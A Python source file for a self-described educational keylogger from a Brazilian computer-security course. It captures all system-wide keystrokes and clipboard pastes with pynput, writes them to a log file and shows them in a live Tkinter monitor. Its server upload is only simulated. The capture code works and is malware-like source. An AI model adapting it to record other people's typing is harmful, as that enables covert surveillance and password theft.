"""
================================================================================
  KEYLOGGER EDUCACIONAL
  Disciplina: Segurança Computacional
================================================================================
"""

import threading
import time
import subprocess
import re
from datetime import datetime
from pathlib import Path
from pynput import keyboard
from pynput.keyboard import Key, KeyCode
import tkinter as tk
from tkinter import scrolledtext


# ─────────────────────────────────────────────────────────────────────────────
# Clipboard multiplataforma
# ─────────────────────────────────────────────────────────────────────────────
def _read_clipboard() -> str:
    try:
        import tkinter as _tk
        r = _tk.Tk()
        r.withdraw()
        text = r.clipboard_get()
        r.destroy()
        return text
    except Exception:
        pass
    for cmd in (["xclip", "-selection", "clipboard", "-o"],
                ["xsel", "--clipboard", "--output"],
                ["pbpaste"]):
        try:
            return subprocess.check_output(cmd, timeout=1).decode("utf-8", errors="replace")
        except Exception:
            continue
    return ""


# ─────────────────────────────────────────────────────────────────────────────
def _get_caps_lock_state() -> bool:
    """
    ✅ FIX Bug 1 — Lê o estado REAL do Caps Lock no sistema operacional.
    Tenta via 'xset q' (Linux/X11). Em caso de falha, retorna False.
    """
    try:
        result = subprocess.check_output(["xset", "q"], timeout=1).decode()
        return bool(re.search(r"Caps Lock:\s+on", result, re.IGNORECASE))
    except Exception:
        pass
    # Fallback: tenta via 'xdotool getmodifiers' (disponível em alguns sistemas)
    try:
        result = subprocess.check_output(["xdotool", "getmodifiers"], timeout=1).decode()
        # Bit 1 (valor 2) é Caps Lock em XKB
        mods = int(result.strip())
        return bool(mods & 2)
    except Exception:
        pass
    return False  # fallback seguro


# ─────────────────────────────────────────────────────────────────────────────
class KeyLogger:
    def __init__(self, log_filepath: str = "log.txt"):
        self.log_filepath = Path(log_filepath)
        self.stop_event = threading.Event()
        self.stop_key = Key.esc
        self.stop_count = 0
        self.max_stop_count = 3
        self.key_count = 0
        self.start_time = datetime.now()

        # Buffer de texto digitado — APENAS o conteúdo do usuário, sem cabeçalho
        self.user_input_buffer = ""

        # ✅ FIX Bug 1 — inicializa com o estado REAL do Caps Lock no SO
        self.caps_lock_active = _get_caps_lock_state()
        print(f"\033[90m[INIT] Caps Lock inicial: {'ON' if self.caps_lock_active else 'OFF'}\033[0m")

        self.shift_active = False
        self.ctrl_active = False
        self.alt_active = False

        # Dead key (tecla morta) pendente
        self._dead_key_pending: str | None = None

        # ✅ FIX Bug 2 — mapa de substituição para chars mal emitidos pelo
        # pynput/X11 no layout ABNT2 no Linux. O X11 mapeia certas combinações
        # para caracteres Unicode que não correspondem ao que está impresso na
        # tecla. Exemplos comuns:
        #   Shift+;  → \xbf (U+00BF  ¿  interrogação invertida) deveria ser ":"
        #   ;        → \xba (U+00BA  º  ordinal masculino)       deveria ser ";"
        #   ´ (agudo)→ \xb4 (U+00B4) — esse já está correto, mas mapeamos por
        #              segurança caso algum driver reporte diferente
        self._abnt2_char_fix: dict[str, str] = {
            "\xbf": ":",   # Shift+; → dois pontos  (bug reportado: aparecia "?")
            "\xba": ";",   # ;       → ponto e vírgula
            "\xb4": "´",   # acento agudo (normalização)
            "\xa8": "\"",  # trema solto em alguns layouts → aspas
        }

        # ── ABNT2: chars reais emitidos pelo pynput ────────────────────
        self._dead_combinations: dict[tuple[str, str], str] = {
            # Til ~ (tecla ao lado do 1, sem shift = ~  no ABNT2)
            ("~", "a"): "ã", ("~", "A"): "Ã", ("~", "o"): "õ", ("~", "O"): "Õ",
            ("~", "n"): "ñ", ("~", "N"): "Ñ",

            # Agudo ´ (tecla ao lado do P, sem shift = ´)
            ("´", "a"): "á", ("´", "A"): "Á", ("´", "e"): "é", ("´", "E"): "É",
            ("´", "i"): "í", ("´", "I"): "Í", ("´", "o"): "ó", ("´", "O"): "Ó",
            ("´", "u"): "ú", ("´", "U"): "Ú",

            # Grave ` (AltGr+\ ou teclado internacional)
            ("`", "a"): "à", ("`", "A"): "À", ("`", "e"): "è", ("`", "E"): "È",
            ("`", "i"): "ì", ("`", "I"): "Ì", ("`", "o"): "ò", ("`", "O"): "Ò",
            ("`", "u"): "ù", ("`", "U"): "Ù",

            # Circunflexo ^ — no ABNT2 o pynput emite "{" como dead key (sem Shift)
            # e "^" com Shift; mapeamos os dois por segurança
            ("{", "a"): "â", ("{", "A"): "Â", ("{", "e"): "ê", ("{", "E"): "Ê",
            ("{", "i"): "î", ("{", "I"): "Î", ("{", "o"): "ô", ("{", "O"): "Ô",
            ("{", "u"): "û", ("{", "U"): "Û",
            ("^", "a"): "â", ("^", "A"): "Â", ("^", "e"): "ê", ("^", "E"): "Ê",
            ("^", "i"): "î", ("^", "I"): "Î", ("^", "o"): "ô", ("^", "O"): "Ô",
            ("^", "u"): "û", ("^", "U"): "Û",
        }

        self._dead_key_chars: set[str] = {"~", "´", "`", "^", "{"}

        # Teclas que produzem texto
        self.output_keys = {
            Key.space: " ",
            Key.enter: "\n",
            Key.tab: "    ",
        }

        # ── TODAS as teclas modificadoras conhecidas — nenhuma aparece no monitor ──
        self.modifier_keys = {
            Key.shift, Key.shift_r,
            Key.ctrl_l, Key.ctrl_r,
            Key.alt_l, Key.alt_r, Key.alt_gr,
            Key.cmd, Key.cmd_r,
            Key.caps_lock,
            Key.num_lock,
            Key.scroll_lock,
            Key.menu,
        }

        # Teclas de ação → [NOME]
        self.special_action_keys = {
            Key.up, Key.down, Key.left, Key.right,
            Key.home, Key.end, Key.page_up, Key.page_down,
            Key.insert, Key.delete,
            Key.f1,  Key.f2,  Key.f3,  Key.f4,
            Key.f5,  Key.f6,  Key.f7,  Key.f8,
            Key.f9,  Key.f10, Key.f11, Key.f12,
            Key.pause,
        }

        self._initialize_log()

    # ─────────────────────────────────────────────────────────────────
    # Log
    # ─────────────────────────────────────────────────────────────────
    def _initialize_log(self):
        self.user_input_buffer = ""
        with open(self.log_filepath, "w", encoding="utf-8") as f:
            f.write("")

    def _save_to_log(self):
        """Reescreve o arquivo com o conteúdo atual do buffer."""
        with open(self.log_filepath, "w", encoding="utf-8") as f:
            f.write(self.user_input_buffer)
            f.flush()

    # ─────────────────────────────────────────────────────────────────
    # Processamento de teclas
    # ─────────────────────────────────────────────────────────────────
    def _handle_backspace(self):
        if self.user_input_buffer:
            self.user_input_buffer = self.user_input_buffer[:-1]
            self._save_to_log()
            print("\033[91m[BACKSPACE]\033[0m")

    def _resolve_char(self, raw_char: str) -> str:
        if self._dead_key_pending is not None:
            accent = self._dead_key_pending
            self._dead_key_pending = None
            combined = self._dead_combinations.get((accent, raw_char))
            if combined:
                return combined
            return accent + raw_char
        return raw_char

    def _apply_case(self, char: str) -> str:
        """Aplica Caps Lock e Shift ao caractere."""
        if not char.isalpha():
            return char
        upper = self.caps_lock_active ^ self.shift_active
        return char.upper() if upper else char.lower()

    def _is_printable(self, char: str) -> bool:
        return all((32 <= ord(c) <= 126) or ord(c) >= 160 for c in char) if char else False

    def _process_key(self, key) -> str | None:
        # 1. Modificadores — nunca geram caractere
        if key in self.modifier_keys:
            if key == Key.caps_lock:
                self.caps_lock_active = not self.caps_lock_active
                print(f"\033[90m[CAPS LOCK {'ON' if self.caps_lock_active else 'OFF'}]\033[0m")
            return None

        # 2. Backspace — tratado em _on_press
        if key == Key.backspace:
            return None

        # 3. Espaço, Enter, Tab
        if key in self.output_keys:
            prefix = ""
            if self._dead_key_pending:
                prefix = self._dead_key_pending
                self._dead_key_pending = None
            self.key_count += 1
            return prefix + self.output_keys[key]

        # 4. Tecla com char
        if hasattr(key, "char") and key.char is not None:
            raw = key.char

            print(f"\033[90m[RAW] char={raw!r}  ord={[ord(c) for c in raw]}\033[0m")

            # ✅ FIX Bug 2 — corrige chars mal emitidos pelo pynput/X11 no ABNT2
            # Deve ser feito ANTES de verificar dead keys para não interferir
            raw = self._abnt2_char_fix.get(raw, raw)

            # Dead key
            if raw in self._dead_key_chars:
                self._dead_key_pending = raw
                print(f"\033[90m[DEAD KEY] pendente: {raw!r}\033[0m")
                return None

            char = self._resolve_char(raw)

            if self._is_printable(char):
                if len(char) == 1:
                    char = self._apply_case(char)
                self.key_count += 1
                return char

            print(f"\033[90m[IGNORADO] char não imprimível: {raw!r}  ord={[ord(c) for c in raw]}\033[0m")
            return None

        # 5. KeyCode sem char (dead key solta antes de outra tecla)
        if isinstance(key, KeyCode) and key.char is None:
            if self._dead_key_pending:
                accent = self._dead_key_pending
                self._dead_key_pending = None
                self.key_count += 1
                return accent
            return None

        # 6. Teclas de ação [NOME]
        if key in self.special_action_keys:
            key_name = str(key).replace("Key.", "").upper()
            self.key_count += 1
            return f"[{key_name}]"

        return None

    # ─────────────────────────────────────────────────────────────────
    # Callbacks
    # ─────────────────────────────────────────────────────────────────
    def _on_press(self, key):
        # Rastreia modificadores
        if key in (Key.shift, Key.shift_r):
            self.shift_active = True
        elif key in (Key.ctrl_l, Key.ctrl_r):
            self.ctrl_active = True
        elif key in (Key.alt_l, Key.alt_r, Key.alt_gr):
            self.alt_active = True

        # ESC 3×
        if key == self.stop_key:
            self.stop_count += 1
            if self.stop_count >= self.max_stop_count:
                self._stop_capture()
                return False
        else:
            self.stop_count = 0

        # Backspace
        if key == Key.backspace:
            self._handle_backspace()
            return

        # Atalhos Ctrl+tecla
        if self.ctrl_active and hasattr(key, "char") and key.char is not None:
            c = key.char
            if c == "\x16":       # Ctrl+V — cola clipboard
                pasted = _read_clipboard()
                if pasted:
                    self.user_input_buffer += pasted
                    self._save_to_log()
                    print(f"\033[94m[CTRL+V] {pasted[:40].replace(chr(10),'↵')!r}\033[0m")
                return
            return

        # Alt+tecla: ignorar
        if self.alt_active:
            return

        # Tecla normal
        char = self._process_key(key)
        if char:
            self.user_input_buffer += char
            self._save_to_log()
            display = char.replace("\n", "↵").replace(" ", "·")
            print(f"\033[92m{display}\033[0m", end="", flush=True)

    def _on_release(self, key):
        if key in (Key.shift, Key.shift_r):
            self.shift_active = False
        elif key in (Key.ctrl_l, Key.ctrl_r):
            self.ctrl_active = False
        elif key in (Key.alt_l, Key.alt_r, Key.alt_gr):
            self.alt_active = False

    # ─────────────────────────────────────────────────────────────────
    # Encerramento
    # ─────────────────────────────────────────────────────────────────
    def _stop_capture(self):
        duration = (datetime.now() - self.start_time).total_seconds()
        footer = (
            f"\n\n{'='*60}\n"
            f"  Sessão encerrada: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
            f"  Teclas capturadas: {self.key_count}  |  "
            f"Duração: {duration:.1f}s\n"
            f"{'='*60}\n"
        )
        with open(self.log_filepath, "a", encoding="utf-8") as f:
            f.write(footer)

        print(f"\n✅ Encerrado | teclas={self.key_count} | {duration:.1f}s")
        self.stop_event.set()

    def simulate_server_upload(self):
        count = 0
        while not self.stop_event.is_set():
            time.sleep(10)
            if not self.stop_event.is_set():
                count += 1
                print(f"\033[94m[UPLOAD] pacote #{count}\033[0m")

    def start(self):
        threading.Thread(target=self._run_listener, daemon=True).start()
        threading.Thread(target=self.simulate_server_upload, daemon=True).start()

    def _run_listener(self):
        with keyboard.Listener(on_press=self._on_press, on_release=self._on_release) as lst:
            lst.join()


# ─────────────────────────────────────────────────────────────────────────────
# Monitor gráfico
# ─────────────────────────────────────────────────────────────────────────────
class LogVisualizer:
    def __init__(self, log_filepath: str, stop_event: threading.Event):
        self.log_filepath = Path(log_filepath)
        self.stop_event = stop_event
        self.last_content = ""
        self.root = None
        self.text_area = None
        self._session_start = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    def build_ui(self):
        self.root = tk.Tk()
        self.root.title("Keylogger Educacional — Monitor em Tempo Real")
        self.root.geometry("950x750")
        self.root.configure(bg="#0a0a0a")
        self.root.protocol("WM_DELETE_WINDOW", self._on_close)

        main_frame = tk.Frame(self.root, bg="#0a0a0a")
        main_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)

        tk.Label(
            main_frame,
            text="🔒 KEYLOGGER EDUCACIONAL — MONITORAMENTO EM TEMPO REAL",
            fg="#00ff00", bg="#0a0a0a",
            font=("Courier New", 13, "bold"),
        ).pack(pady=(0, 4))

        tk.Label(
            main_frame,
            text=f"⚠️  DEMONSTRAÇÃO ACADÊMICA — Sessão: {self._session_start}",
            fg="#ff4444", bg="#0a0a0a",
            font=("Courier New", 9),
        ).pack(pady=(0, 8))

        self.text_area = scrolledtext.ScrolledText(
            main_frame,
            bg="#001a00", fg="#00ff00",
            font=("Courier New", 12),
            wrap=tk.WORD,
            insertbackground="#00ff00",
            relief=tk.FLAT,
            bd=2,
        )
        self.text_area.pack(fill=tk.BOTH, expand=True)
        self.text_area.config(state=tk.DISABLED)

        self.status_var = tk.StringVar(value="🟢 ATIVO  |  ESC 3× para encerrar")
        tk.Label(
            main_frame,
            textvariable=self.status_var,
            fg="#00ff00", bg="#0a0a0a",
            font=("Courier New", 9),
            anchor="w",
        ).pack(fill=tk.X, pady=(6, 0))

    def _on_close(self):
        """Fecha a janela e sinaliza encerramento."""
        self.stop_event.set()
        if self.root:
            self.root.destroy()

    def refresh_log(self):
        if self.stop_event.is_set():
            if self.root:
                try:
                    self.root.destroy()
                except Exception:
                    pass
            return

        try:
            if self.log_filepath.exists():
                content = self.log_filepath.read_text(encoding="utf-8")
                if content != self.last_content:
                    self.last_content = content
                    self.text_area.config(state=tk.NORMAL)
                    self.text_area.delete(1.0, tk.END)
                    self.text_area.insert(tk.END, content)
                    self.text_area.see(tk.END)
                    self.text_area.config(state=tk.DISABLED)

                    chars = len(content.replace("\n", ""))
                    self.status_var.set(f"🟢 ATIVO  |  {chars} caracteres  |  ESC 3× para encerrar")
        except Exception:
            pass

        if self.root:
            self.root.after(300, self.refresh_log)

    def run(self):
        self.build_ui()
        self.refresh_log()
        self.root.mainloop()


# ─────────────────────────────────────────────────────────────────────────────
if __name__ == "__main__":
    import os
    os.system("clear" if os.name == "posix" else "cls")
    print("=" * 55)
    print("  KEYLOGGER EDUCACIONAL v3")
    print("=" * 55)
    print("  ESC 3× para encerrar")
    print("-" * 55)

    logger = KeyLogger("log.txt")
    logger.start()
    ui = LogVisualizer("log.txt", logger.stop_event)

    try:
        ui.run()
    except KeyboardInterrupt:
        pass

    print("\n✅ Programa encerrado")